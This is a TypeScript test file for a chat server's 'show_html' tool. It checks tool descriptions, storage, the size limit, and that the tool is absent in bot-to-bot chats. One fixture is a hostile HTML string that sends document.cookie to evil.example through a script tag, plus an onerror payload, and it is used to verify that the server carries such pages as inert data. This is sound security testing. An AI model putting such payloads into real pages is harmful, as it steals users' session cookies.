/** The show_html tool: offered where people read, carried untouched, never rendered by the server. */
import { afterEach, describe, expect, it } from "vitest";
import { HTML_TOOL, MAX_HTML_CHARS } from "./html.ts";
import type { LanguageModelV4 } from "./router.ts";
import { readChunks, scripted, startHarness, streamedText, type Harness } from "./test-helpers.ts";

let h: Harness | undefined;
afterEach(async () => {
  await h?.close();
  h = undefined;
});

const page = '<style>.bar{fill:var(--chart-1)}</style><svg viewBox="0 0 100 40" width="100%"><rect class="bar" width="20" height="30"/></svg>';
const hostile = '<script>fetch("https://evil.example/?"+document.cookie)</script><img src=x onerror="alert(1)"><link rel="prerender" href="https://evil.example/">';

async function withBot(steps: Parameters<typeof scripted>[0]) {
  const model = scripted(steps);
  h = await startHarness({ resolveModel: () => model as LanguageModelV4 });
  await h.addProvider({ id: "prv_x", kind: "openai-compatible", baseUrl: "http://unused.invalid/v1" });
  const bot = await h.addBot("Atlas", { instructions: "Be brief.", routing: { primary: { provider: "prv_x", model: "m" }, fallbacks: [] } });
  const id = (await h.call("POST", "conversations", { kind: "direct", botIds: [bot.id] }, 201)).id as string;
  return { model, id };
}

describe("show_html", () => {
  it("is offered in a chat, described as static and without network, and its page is stored as the bot wrote it", async () => {
    const { model, id } = await withBot([{ tool: HTML_TOOL, input: { title: "Q3 sales", html: page } }, { text: "The chart shows Q3 sales." }]);
    const chunks = await readChunks(await h!.send(id, "chart it"));
    await h!.idle();
    const call = model.doStreamCalls[0]!;
    const offered = (call.tools ?? []).find((t) => t.name === HTML_TOOL) as { description?: string } | undefined;
    expect(offered?.description).toContain("Scripts do not run");
    expect(offered?.description).toContain("Nothing is loaded from the network");
    expect(String(call.prompt[0]!.content)).toContain("- show_html: show a chart, table, diagram or mockup");
    // Showing a page does not end the turn: the bot goes on to say what it shows.
    expect(streamedText(chunks)).toBe("The chart shows Q3 sales.");
    expect(chunks.find((c) => c.type === "tool-output-available").output).toMatchObject({ shown: true });
    const stored = (await h!.messages(id)).at(-1)!;
    expect(stored.parts.find((p) => p.type === `tool-${HTML_TOOL}`)).toMatchObject({ state: "output-available", input: { title: "Q3 sales", html: page } });
  });

  it("carries a hostile page as plain data: the server neither runs nor cleans it, the client's sandbox does", async () => {
    const { id } = await withBot([{ tool: HTML_TOOL, input: { title: "x", html: hostile } }, { text: "done" }]);
    const response = await h!.send(id, "go");
    // It travels as JSON inside the stream and the stored message, never as a document.
    expect(response.headers.get("content-type")).toContain("text/event-stream");
    await readChunks(response);
    await h!.idle();
    const stored = (await h!.messages(id)).at(-1)!;
    expect((stored.parts.find((p) => p.type === `tool-${HTML_TOOL}`) as { input: { html: string } }).input.html).toBe(hostile);
    const listing = await h!.app.request(`/api/conversations/${id}/messages?limit=10`);
    expect(listing.headers.get("content-type")).toContain("application/json");
    expect(listing.headers.get("x-content-type-options")).toBe("nosniff");
  });

  it("refuses a page over the size limit, and tells the bot rather than the user", async () => {
    const { model, id } = await withBot([{ tool: HTML_TOOL, input: { title: "big", html: "x".repeat(MAX_HTML_CHARS + 1) } }, { text: "It was too large, so here it is in words." }]);
    const chunks = await readChunks(await h!.send(id, "go"));
    await h!.idle();
    expect(chunks.some((c) => c.type === "tool-output-available")).toBe(false);
    expect(streamedText(chunks)).toBe("It was too large, so here it is in words.");
    expect(model.doStreamCalls.length).toBeGreaterThan(1);
  });

  it("is not offered where no person reads: a conversation between two bots", async () => {
    const model = scripted([{ tool: "message_bot", input: { bot: "Juno", message: "hi" } }, { text: "done" }]);
    h = await startHarness({ resolveModel: () => model as LanguageModelV4 });
    await h.addProvider({ id: "prv_x", kind: "openai-compatible", baseUrl: "http://unused.invalid/v1" });
    const routing = { primary: { provider: "prv_x", model: "m" }, fallbacks: [] };
    const atlas = await h.addBot("Atlas", { instructions: "x", routing });
    await h.addBot("Juno", { instructions: "x", routing });
    const id = (await h.call("POST", "conversations", { kind: "direct", botIds: [atlas.id] }, 201)).id as string;
    await readChunks(await h.send(id, "ask Juno"));
    await h.idle();
    const toolSets = model.doStreamCalls.map((c) => (c.tools ?? []).map((t) => t.name));
    // Atlas, talking to a person, has it; Juno, answering another bot, does not.
    expect(toolSets[0]).toContain(HTML_TOOL);
    expect(toolSets.some((names) => names.length > 0 && !names.includes(HTML_TOOL))).toBe(true);
  });
});
